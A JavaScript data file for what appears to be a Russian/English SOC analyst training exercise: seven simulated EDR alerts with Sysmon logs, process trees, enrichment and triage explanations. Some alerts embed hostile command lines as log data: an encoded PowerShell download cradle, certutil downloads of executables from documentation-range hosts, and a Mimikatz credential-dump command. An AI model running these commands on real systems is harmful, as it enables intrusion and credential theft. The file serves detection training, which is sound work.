// True Positive: EDR / endpoint alerts. Same rules as alerts.js: neutral rule names, raw facts, no long dashes.
(function () {
  const R = (ru, en) => ({ ru, en });
  const ENC_A = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADIAMwAvAHUAcABkAC4AcABzADEAJwApAA==";
  const ENC_B = "RwBlAHQALQBDAGkAbQBJAG4AcwB0AGEAbgBjAGUAIABXAGkAbgAzADIAXwBQAHIAbwBkAHUAYwB0ACAAfAAgAFMAZQBsAGUAYwB0AC0ATwBiAGoAZQBjAHQAIABOAGEAbQBlACwAVgBlAHIAcwBpAG8AbgAgAHwAIABFAHgAcABvAHIAdAAtAEMAcwB2ACAAQwA6AFwAVwBpAG4AZABvAHcAcwBcAEMAQwBNAFwASQBuAHYAZQBuAHQAbwByAHkAXABhAHAAcABzAC4AYwBzAHYAIAAtAE4AbwBUAHkAcABlAEkAbgBmAG8AcgBtAGEAdABpAG8AbgA=";

  window.ALERTS = (window.ALERTS || []).concat([
    {
      id: "edr-001", topic: "edr", severity: "high", ruleId: "EDR-PROC-031",
      rule: R("Офисное приложение запустило интерпретатор", "Office application spawned an interpreter"),
      query: "source=Sysmon EventID=1 ParentImage IN (\"*\\\\WINWORD.EXE\",\"*\\\\EXCEL.EXE\") Image IN (\"*\\\\powershell.exe\",\"*\\\\cmd.exe\",\"*\\\\wscript.exe\")",
      hist: { start: "10:36", step: 1, data: [0, 0, 0, 0, 0, 1, 3, 0, 0, 0, 0, 0] },
      events: [
        { t: "10:41:12", eid: 1, host: "WS-ACC-09", user: "e.ivanova", src: "", info: "Image=C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE CommandLine=\"WINWORD.EXE /n C:\\Users\\e.ivanova\\Downloads\\Акт_сверки_декабрь.doc\"" },
        { t: "10:41:19", eid: 1, host: "WS-ACC-09", user: "e.ivanova", src: "", info: "Image=C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe ParentImage=WINWORD.EXE CommandLine=\"powershell.exe -nop -w hidden -enc " + ENC_A + "\"" },
        { t: "10:41:20", eid: 3, host: "WS-ACC-09", user: "e.ivanova", src: "", info: "Image=powershell.exe DestinationIp=198.51.100.23 DestinationPort=80" },
        { t: "10:41:22", eid: 3, host: "WS-ACC-09", user: "e.ivanova", src: "", info: "Image=powershell.exe DestinationIp=198.51.100.23 DestinationPort=443" }
      ],
      tree: { n: "explorer.exe", pid: 4120, user: "e.ivanova", kids: [
        { n: "WINWORD.EXE", pid: 7312, cmd: "/n C:\\Users\\e.ivanova\\Downloads\\Акт_сверки_декабрь.doc", kids: [
          { n: "powershell.exe", pid: 7788, cmd: "-nop -w hidden -enc SQBFAFgAIAAo...", flag: true, net: "198.51.100.23:80, :443" }
        ]}
      ]},
      enrich: [
        { title: R("Пользователь", "User"), name: "e.ivanova", rows: [[R("Отдел", "Department"), R("бухгалтерия", "accounting")]] },
        { title: R("Почта", "Mail"), name: "10:38", rows: [
          [R("Отправитель", "Sender"), "buh@partner-docs.example"],
          [R("Вложение", "Attachment"), R("Акт_сверки_декабрь.doc, макросы: да", "Акт_сверки_декабрь.doc, macros: yes")],
          [R("Писем от отправителя ранее", "Previous emails from sender"), "0"]
        ]},
        { title: R("IP-адрес", "IP address"), name: "198.51.100.23", rows: [
          [R("Тип", "Type"), R("внешний", "external")],
          [R("Первое появление", "First seen"), "22.12 10:41"],
          [R("Репутация (TI)", "Reputation (TI)"), R("нет данных", "no data")]
        ]}
      ],
      verdict: "attack", actions: ["isolate", "escalate"],
      mitre: "T1566.001 Spearphishing Attachment, T1059.001 PowerShell",
      explain: {
        ru: "Word в обычной работе не запускает PowerShell. Здесь документ из письма от нового отправителя запустил скрытый PowerShell с -enc и сразу соединился с внешним IP. Декодер показывает классический download cradle: IEX (New-Object Net.WebClient).DownloadString(...). Изолировать WS-ACC-09, эскалировать, заблокировать адрес и отправителя, поискать это письмо у других сотрудников.",
        en: "In normal work Word does not launch PowerShell. Here a document from a first-time sender started a hidden PowerShell with -enc that immediately connected to an external IP. The decoder shows a classic download cradle: IEX (New-Object Net.WebClient).DownloadString(...). Isolate WS-ACC-09, escalate, block the address and the sender, search for the same email in other mailboxes."
      }
    },
    {
      id: "edr-002", topic: "edr", severity: "critical", ruleId: "EDR-CRED-004",
      rule: R("Доступ к памяти процесса lsass.exe", "Access to lsass.exe process memory"),
      query: "source=Sysmon EventID=10 TargetImage=\"*\\\\lsass.exe\" GrantedAccess IN (\"0x1010\",\"0x1410\",\"0x1FFFFF\")",
      hist: { start: "14:55", step: 1, data: [0, 0, 0, 0, 1, 1, 2, 3, 0, 0, 0, 0] },
      events: [
        { t: "14:59:31", eid: 1, host: "SRV-WEB01", user: "IIS APPPOOL\\portal", src: "", info: "Image=C:\\Windows\\System32\\cmd.exe ParentImage=C:\\Windows\\System32\\inetsrv\\w3wp.exe CommandLine=\"cmd.exe /c whoami /priv\"" },
        { t: "15:01:02", eid: 11, host: "SRV-WEB01", user: "IIS APPPOOL\\portal", src: "", info: "Image=cmd.exe TargetFilename=C:\\Users\\Public\\svch0st.exe" },
        { t: "15:02:44", eid: 1, host: "SRV-WEB01", user: "IIS APPPOOL\\portal", src: "", info: "Image=C:\\Users\\Public\\svch0st.exe Signed=false CommandLine=\"svch0st.exe privilege::debug sekurlsa::logonpasswords exit\"" },
        { t: "15:02:45", eid: 10, host: "SRV-WEB01", user: "IIS APPPOOL\\portal", src: "", info: "SourceImage=C:\\Users\\Public\\svch0st.exe TargetImage=C:\\Windows\\System32\\lsass.exe GrantedAccess=0x1010" },
        { t: "15:02:47", eid: 11, host: "SRV-WEB01", user: "IIS APPPOOL\\portal", src: "", info: "Image=svch0st.exe TargetFilename=C:\\Users\\Public\\out.txt" }
      ],
      tree: { n: "services.exe", pid: 640, user: "SYSTEM", kids: [
        { n: "w3wp.exe", pid: 3320, user: "IIS APPPOOL\\portal", cmd: "-ap \"portal\"", kids: [
          { n: "cmd.exe", pid: 5120, cmd: "/c whoami /priv" },
          { n: "cmd.exe", pid: 5188, cmd: "/c certutil -urlcache -f http://203.0.113.15/s.exe C:\\Users\\Public\\svch0st.exe", kids: [
            { n: "svch0st.exe", pid: 5240, cmd: "privilege::debug sekurlsa::logonpasswords exit", flag: true }
          ]}
        ]}
      ]},
      enrich: [
        { title: R("Актив", "Asset"), name: "SRV-WEB01", rows: [
          [R("Роль", "Role"), R("веб-сервер портала, IIS", "portal web server, IIS")],
          [R("Доступ из интернета", "Internet-facing"), R("да, TCP/443", "yes, TCP/443")]
        ]},
        { title: R("Файл", "File"), name: "svch0st.exe", rows: [
          [R("Подпись", "Signature"), R("нет", "none")],
          [R("Распространённость", "Prevalence"), R("1 хост в компании", "1 host in the company")],
          [R("Первое появление", "First seen"), "22.12 15:01"]
        ]}
      ],
      verdict: "attack", actions: ["isolate", "escalate"],
      mitre: "T1003.001 LSASS Memory, T1505.003 Web Shell",
      explain: {
        ru: "Дерево процессов рассказывает всю историю: веб-сервер IIS (w3wp.exe) запускает cmd. Так выглядит веб-шелл. Дальше certutil скачивает неподписанный svch0st.exe (имя маскируется под svchost), а его командная строка это синтаксис Mimikatz. Доступ к lsass с правами 0x1010 нужен для чтения паролей из памяти. Изолировать сервер, эскалировать, считать скомпрометированными все учётки, которые входили на SRV-WEB01.",
        en: "The process tree tells the whole story: the IIS web server (w3wp.exe) spawns cmd, which is what a web shell looks like. Then certutil downloads an unsigned svch0st.exe (named to look like svchost), and its command line is Mimikatz syntax. Access to lsass with 0x1010 rights is used to read passwords from memory. Isolate the server, escalate, treat every account that logged on to SRV-WEB01 as compromised."
      }
    },
    {
      id: "edr-003", topic: "edr", severity: "high", ruleId: "EDR-LOL-012",
      rule: R("Сетевая загрузка через системную утилиту", "Network download via a system utility"),
      query: "source=Sysmon EventID=1 Image=\"*\\\\certutil.exe\" CommandLine=\"*urlcache*\"",
      hist: { start: "13:15", step: 1, data: [0, 0, 0, 0, 0, 4, 0, 0, 0, 0] },
      events: [
        { t: "13:19:58", eid: 1, host: "WS-SALES-07", user: "m.belova", src: "", info: "Image=C:\\Windows\\System32\\wscript.exe CommandLine=\"wscript.exe C:\\Users\\m.belova\\Downloads\\Счет_4471.js\"" },
        { t: "13:20:03", eid: 1, host: "WS-SALES-07", user: "m.belova", src: "", info: "Image=C:\\Windows\\System32\\certutil.exe ParentImage=cmd.exe CommandLine=\"certutil.exe -urlcache -split -f http://203.0.113.140/invoice.exe C:\\Users\\m.belova\\AppData\\Local\\Temp\\inv.exe\"" },
        { t: "13:20:04", eid: 3, host: "WS-SALES-07", user: "m.belova", src: "", info: "Image=certutil.exe DestinationIp=203.0.113.140 DestinationPort=80" },
        { t: "13:20:06", eid: 11, host: "WS-SALES-07", user: "m.belova", src: "", info: "Image=certutil.exe TargetFilename=C:\\Users\\m.belova\\AppData\\Local\\Temp\\inv.exe" },
        { t: "13:20:09", eid: 1, host: "WS-SALES-07", user: "m.belova", src: "", info: "Image=C:\\Users\\m.belova\\AppData\\Local\\Temp\\inv.exe Signed=false ParentImage=cmd.exe" }
      ],
      tree: { n: "explorer.exe", pid: 3904, user: "m.belova", kids: [
        { n: "wscript.exe", pid: 6020, cmd: "C:\\Users\\m.belova\\Downloads\\Счет_4471.js", kids: [
          { n: "cmd.exe", pid: 6044, cmd: "/c certutil ... && %TEMP%\\inv.exe", kids: [
            { n: "certutil.exe", pid: 6060, cmd: "-urlcache -split -f http://203.0.113.140/invoice.exe", flag: true, net: "203.0.113.140:80" },
            { n: "inv.exe", pid: 6112, cmd: "", flag: true }
          ]}
        ]}
      ]},
      enrich: [
        { title: R("Пользователь", "User"), name: "m.belova", rows: [[R("Отдел", "Department"), R("продажи", "sales")]] },
        { title: R("Файл", "File"), name: "inv.exe", rows: [
          [R("Подпись", "Signature"), R("нет", "none")],
          [R("Распространённость", "Prevalence"), R("1 хост в компании", "1 host in the company")]
        ]},
        { title: R("IP-адрес", "IP address"), name: "203.0.113.140", rows: [
          [R("Тип", "Type"), R("внешний", "external")],
          [R("Первое появление", "First seen"), "22.12 13:20"]
        ]}
      ],
      verdict: "attack", actions: ["isolate", "escalate"],
      mitre: "T1105 Ingress Tool Transfer, T1059.007 JavaScript",
      explain: {
        ru: "certutil нужен для работы с сертификатами, а ключи -urlcache -f превращают его в загрузчик файлов. Это классический LOLBin. Родитель цепочки wscript с .js из Загрузок: фишинговый скрипт под видом счёта. Итог: скачан и запущен неподписанный exe из Temp. Изолировать WS-SALES-07, эскалировать, заблокировать IP. Профилактика: открывать .js в Блокноте, а не в wscript.",
        en: "certutil is meant for certificates, but -urlcache -f turns it into a file downloader, a classic LOLBin. The chain starts with wscript running a .js from Downloads: a phishing script posing as an invoice. Result: an unsigned exe downloaded to Temp and executed. Isolate WS-SALES-07, escalate, block the IP. Prevention: make .js open in Notepad instead of wscript."
      }
    },
    {
      id: "edr-004", topic: "edr", severity: "medium", ruleId: "EDR-PS-020",
      rule: R("Запуск PowerShell с закодированной командой", "PowerShell with an encoded command"),
      query: "source=Sysmon EventID=1 Image=\"*\\\\powershell.exe\" CommandLine IN (\"*-enc*\",\"*-EncodedCommand*\")",
      hist: { start: "10:56", step: 1, data: [0, 0, 0, 0, 312, 540, 260, 72, 0, 0, 0, 0] },
      events: [
        { t: "11:00:02", eid: 1, host: "WS-ACC-09", user: "SYSTEM", src: "", info: "Image=C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe ParentImage=C:\\Windows\\CCM\\CcmExec.exe CommandLine=\"powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand " + ENC_B + "\"" },
        { t: "11:00:05", eid: 11, host: "WS-ACC-09", user: "SYSTEM", src: "", info: "Image=powershell.exe TargetFilename=C:\\Windows\\CCM\\Inventory\\apps.csv" },
        { more: R("такие же события на 1 184 хостах с 11:00 до 11:04", "identical events on 1,184 hosts between 11:00 and 11:04") }
      ],
      tree: { n: "services.exe", pid: 652, user: "SYSTEM", kids: [
        { n: "CcmExec.exe", pid: 2210, cmd: "", kids: [
          { n: "powershell.exe", pid: 9012, cmd: "-NoProfile -ExecutionPolicy Bypass -EncodedCommand RwBlAHQA...", flag: true }
        ]}
      ]},
      enrich: [
        { title: R("Файл", "File"), name: "CcmExec.exe", rows: [
          [R("Продукт", "Product"), "Microsoft Configuration Manager (SCCM) client"],
          [R("Подпись", "Signature"), R("Microsoft Corporation, валидна", "Microsoft Corporation, valid")]
        ]},
        { title: R("История", "History"), name: "30 дн / 30 days", rows: [
          [R("Такие же запуски", "Same launches"), R("ежедневно в 11:00 на всех ПК", "daily at 11:00 on all PCs")]
        ]},
        { title: R("Service Desk", "Service Desk"), name: "CHG-0990", rows: [
          [R("Статус", "Status"), R("регулярная, одобрена", "recurring, approved")],
          [R("Описание", "Description"), R("ежедневная инвентаризация ПО через SCCM в 11:00", "daily software inventory via SCCM at 11:00")]
        ]}
      ],
      verdict: "benign", actions: ["close"],
      mitre: "T1059.001 PowerShell",
      explain: {
        ru: "Закодированный PowerShell подозрителен сам по себе, поэтому правило и сработало. Но декодер показывает безобидную инвентаризацию: Get-CimInstance Win32_Product ... Export-Csv. Родитель подписанный агент SCCM, запуск от SYSTEM, по расписанию на всех ПК, есть регулярная заявка. Это шум. Закрыть и сделать исключение по родителю CcmExec.exe и точной командной строке, а не по всем -enc.",
        en: "Encoded PowerShell is suspicious by itself, which is why the rule fired. But the decoder shows a harmless inventory: Get-CimInstance Win32_Product ... Export-Csv. The parent is the signed SCCM agent, running as SYSTEM, on schedule on all PCs, with a recurring change. Benign. Close it and add an exclusion by parent CcmExec.exe and the exact command line, not for every -enc."
      }
    },
    {
      id: "edr-005", topic: "edr", severity: "critical", ruleId: "EDR-RANSOM-002",
      rule: R("Массовое изменение файлов", "Mass file modification"),
      query: "source=Sysmon EventID=11 | stats count by Image, host | where count > 2000 /5m",
      hist: { start: "09:26", step: 1, data: [0, 0, 0, 0, 0, 2400, 3900, 4100, 3800, 2600, 1600, 0] },
      events: [
        { t: "09:31:10", eid: 11, host: "SRV-FILE02", user: "SYSTEM", src: "", info: "Image=C:\\Windows\\System32\\dfsrs.exe TargetFilename=D:\\Shares\\Finance\\2026\\Отчёт_Q3.xlsx" },
        { t: "09:31:10", eid: 11, host: "SRV-FILE02", user: "SYSTEM", src: "", info: "Image=C:\\Windows\\System32\\dfsrs.exe TargetFilename=D:\\Shares\\Finance\\2026\\Бюджет_2027.xlsx" },
        { more: R("ещё 18 400 файлов за 6 минут, все записи от dfsrs.exe", "18,400 more files in 6 minutes, all written by dfsrs.exe") },
        { t: "09:37:02", eid: 11, host: "SRV-FILE02", user: "SYSTEM", src: "", info: "Image=C:\\Windows\\System32\\dfsrs.exe TargetFilename=D:\\Shares\\Sales\\Договоры\\Договор_2211.docx" }
      ],
      enrich: [
        { title: R("Актив", "Asset"), name: "SRV-FILE02", rows: [
          [R("Роль", "Role"), R("файловый сервер, реплика DFS для SRV-FILE01", "file server, DFS replica of SRV-FILE01")]
        ]},
        { title: R("Файл", "File"), name: "dfsrs.exe", rows: [
          [R("Продукт", "Product"), R("служба репликации DFS", "DFS Replication service")],
          [R("Подпись", "Signature"), R("Microsoft Corporation, валидна", "Microsoft Corporation, valid")]
        ]},
        { title: R("Анализ файлов", "File analysis"), name: "EDR", rows: [
          [R("Новые расширения", "New extensions"), R("нет", "none")],
          [R("Энтропия содержимого", "Content entropy"), R("без изменений", "unchanged")],
          [R("Файлы-записки", "Note files"), R("не найдены", "not found")]
        ]},
        { title: R("Service Desk", "Service Desk"), name: "INC-1198", rows: [
          [R("Статус", "Status"), R("решён в 09:25", "resolved at 09:25")],
          [R("Описание", "Description"), R("восстановлен канал между площадками после сбоя", "inter-site link restored after an outage")]
        ]}
      ],
      verdict: "fp", actions: ["close"],
      mitre: "",
      explain: {
        ru: "Правило считает массовую запись файлов признаком шифровальщика. Но пишет подписанная служба репликации DFS, и началось это сразу после восстановления канала между площадками: реплика догоняет изменения. Расширения и энтропия прежние, записок о выкупе нет. Шифровальщик меняет и то и другое. Ложное срабатывание. Закрыть, предложить исключение для dfsrs.exe по пути и подписи.",
        en: "The rule treats mass file writes as a ransomware sign. But the writer is the signed DFS Replication service, starting right after the inter-site link came back: the replica is catching up. Extensions and entropy are unchanged and there are no ransom notes, while ransomware changes both. False positive. Close it and propose an exclusion for dfsrs.exe by path and signature."
      }
    },
    {
      id: "edr-006", topic: "edr", severity: "high", ruleId: "EDR-NET-017",
      rule: R("Сетевая активность rundll32.exe", "rundll32.exe network activity"),
      query: "source=Sysmon EventID=3 Image=\"*\\\\rundll32.exe\" dest_zone=internet",
      hist: { start: "08:10", step: 1, data: [0, 0, 2, 1, 1, 1, 1, 1, 1, 1, 1, 1] },
      events: [
        { t: "08:11:58", eid: 13, host: "WS-HR-03", user: "o.kim", src: "", info: "TargetObject=HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\MsCache Details=\"rundll32.exe C:\\Users\\o.kim\\AppData\\Roaming\\Microsoft\\Crypto\\mscache.dll,#1\"" },
        { t: "08:12:00", eid: 1, host: "WS-HR-03", user: "o.kim", src: "", info: "Image=C:\\Windows\\System32\\rundll32.exe ParentImage=explorer.exe CommandLine=\"rundll32.exe C:\\Users\\o.kim\\AppData\\Roaming\\Microsoft\\Crypto\\mscache.dll,#1\"" },
        { t: "08:12:31", eid: 3, host: "WS-HR-03", user: "o.kim", src: "", info: "Image=rundll32.exe DestinationIp=203.0.113.77 DestinationPort=443 SNI=cdn-mscache.example" },
        { t: "08:13:31", eid: 3, host: "WS-HR-03", user: "o.kim", src: "", info: "Image=rundll32.exe DestinationIp=203.0.113.77 DestinationPort=443 SNI=cdn-mscache.example" },
        { more: R("ещё 182 соединения, интервал 60 с ± 2 с, около 1,2 КБ каждое", "182 more connections, 60 s ± 2 s apart, about 1.2 KB each") }
      ],
      tree: { n: "explorer.exe", pid: 2980, user: "o.kim", kids: [
        { n: "rundll32.exe", pid: 7404, cmd: "C:\\Users\\o.kim\\AppData\\Roaming\\Microsoft\\Crypto\\mscache.dll,#1", flag: true, net: "203.0.113.77:443 / 60 s" }
      ]},
      enrich: [
        { title: R("Пользователь", "User"), name: "o.kim", rows: [[R("Отдел", "Department"), R("отдел кадров", "HR")]] },
        { title: R("Файл", "File"), name: "mscache.dll", rows: [
          [R("Подпись", "Signature"), R("нет", "none")],
          [R("Создан", "Created"), "21.12 17:52"],
          [R("Распространённость", "Prevalence"), R("1 хост в компании", "1 host in the company")]
        ]},
        { title: R("Домен", "Domain"), name: "cdn-mscache.example", rows: [
          [R("Регистрация", "Registered"), "19.12.2026"],
          [R("Обращается хостов в компании", "Hosts in company resolving it"), "1"]
        ]}
      ],
      verdict: "attack", actions: ["isolate", "escalate", "block_ip"],
      mitre: "T1218.011 Rundll32, T1547.001 Registry Run Keys, T1071.001 Web Protocols",
      explain: {
        ru: "Три признака сразу. DLL лежит в AppData и запускается по порядковому номеру (#1), без подписи. Она прописана в автозагрузку через Run. Она стучится наружу ровно раз в 60 секунд одинаковыми порциями: это beaconing, связь с сервером управления. Домен свежий, к нему ходит один хост. Изолировать WS-HR-03, эскалировать, заблокировать IP и домен.",
        en: "Three signs at once. An unsigned DLL in AppData is launched by ordinal (#1). It is registered for autostart via the Run key. It calls out exactly every 60 seconds with same-size chunks: beaconing to a command-and-control server. The domain is fresh and only one host talks to it. Isolate WS-HR-03, escalate, block the IP and domain."
      }
    },
    {
      id: "edr-007", topic: "edr", severity: "high", ruleId: "EDR-LAT-009",
      rule: R("Удалённое выполнение через PsExec", "Remote execution via PsExec"),
      query: "source=Sysmon EventID=1 (Image=\"*\\\\PSEXESVC.exe\" OR ParentImage=\"*\\\\PSEXESVC.exe\")",
      hist: { start: "14:00", step: 2, data: [0, 0, 3, 4, 3, 4, 4, 3, 4, 3, 0, 0] },
      events: [
        { t: "14:05:10", eid: 1, host: "WS-ACC-11", user: "adm.petrov", src: "10.10.2.11", info: "Image=C:\\Windows\\PSEXESVC.exe ParentImage=C:\\Windows\\System32\\services.exe" },
        { t: "14:05:11", eid: 1, host: "WS-ACC-11", user: "adm.petrov", src: "10.10.2.11", info: "Image=C:\\Windows\\System32\\msiexec.exe ParentImage=PSEXESVC.exe CommandLine=\"msiexec.exe /i \\\\SRV-DIST01\\soft\\1C_client_8.3.24.msi /qn\"" },
        { more: R("такие же события на 14 ПК бухгалтерии с 14:05 до 14:21", "identical events on 14 accounting PCs between 14:05 and 14:21") }
      ],
      tree: { n: "services.exe", pid: 640, user: "SYSTEM", kids: [
        { n: "PSEXESVC.exe", pid: 4410, user: "adm.petrov", kids: [
          { n: "msiexec.exe", pid: 4432, cmd: "/i \\\\SRV-DIST01\\soft\\1C_client_8.3.24.msi /qn", flag: true }
        ]}
      ]},
      enrich: [
        { title: R("Пользователь", "User"), name: "adm.petrov", rows: [
          [R("Роль", "Role"), R("администратор домена", "domain administrator")],
          [R("Хост", "Host"), R("10.10.2.11, АРМ администратора", "10.10.2.11, admin workstation")]
        ]},
        { title: R("Service Desk", "Service Desk"), name: "CHG-1061", rows: [
          [R("Статус", "Status"), R("одобрена", "approved")],
          [R("Описание", "Description"), R("обновление клиента 1С на ПК бухгалтерии", "1C client update on accounting PCs")],
          [R("Окно работ", "Change window"), "22.12 14:00-16:00"],
          [R("Исполнитель", "Assignee"), "adm.petrov"]
        ]},
        { title: R("Файл", "File"), name: "PSEXESVC.exe", rows: [[R("Подпись", "Signature"), R("Microsoft (Sysinternals), валидна", "Microsoft (Sysinternals), valid")]] }
      ],
      verdict: "benign", actions: ["close"],
      mitre: "T1569.002 Service Execution",
      explain: {
        ru: "PsExec одинаково любят и админы, и атакующие, поэтому решает контекст. Администратор со своего АРМ, в окне одобренной заявки, ставит MSI из корпоративной шары на ПК из заявки. Это шум. Закрыть. На будущее такие установки лучше делать через SCCM, тогда PsExec в сети будет редкостью, и каждое срабатывание станет ценнее.",
        en: "Admins and attackers love PsExec equally, so context decides. A domain admin, from his admin workstation, within an approved change window, installs an MSI from the corporate share on the PCs listed in the change. Benign. Close it. Going forward such installs are better done via SCCM, so PsExec becomes rare on the network and every alert on it matters more."
      }
    }
  ]);
})();
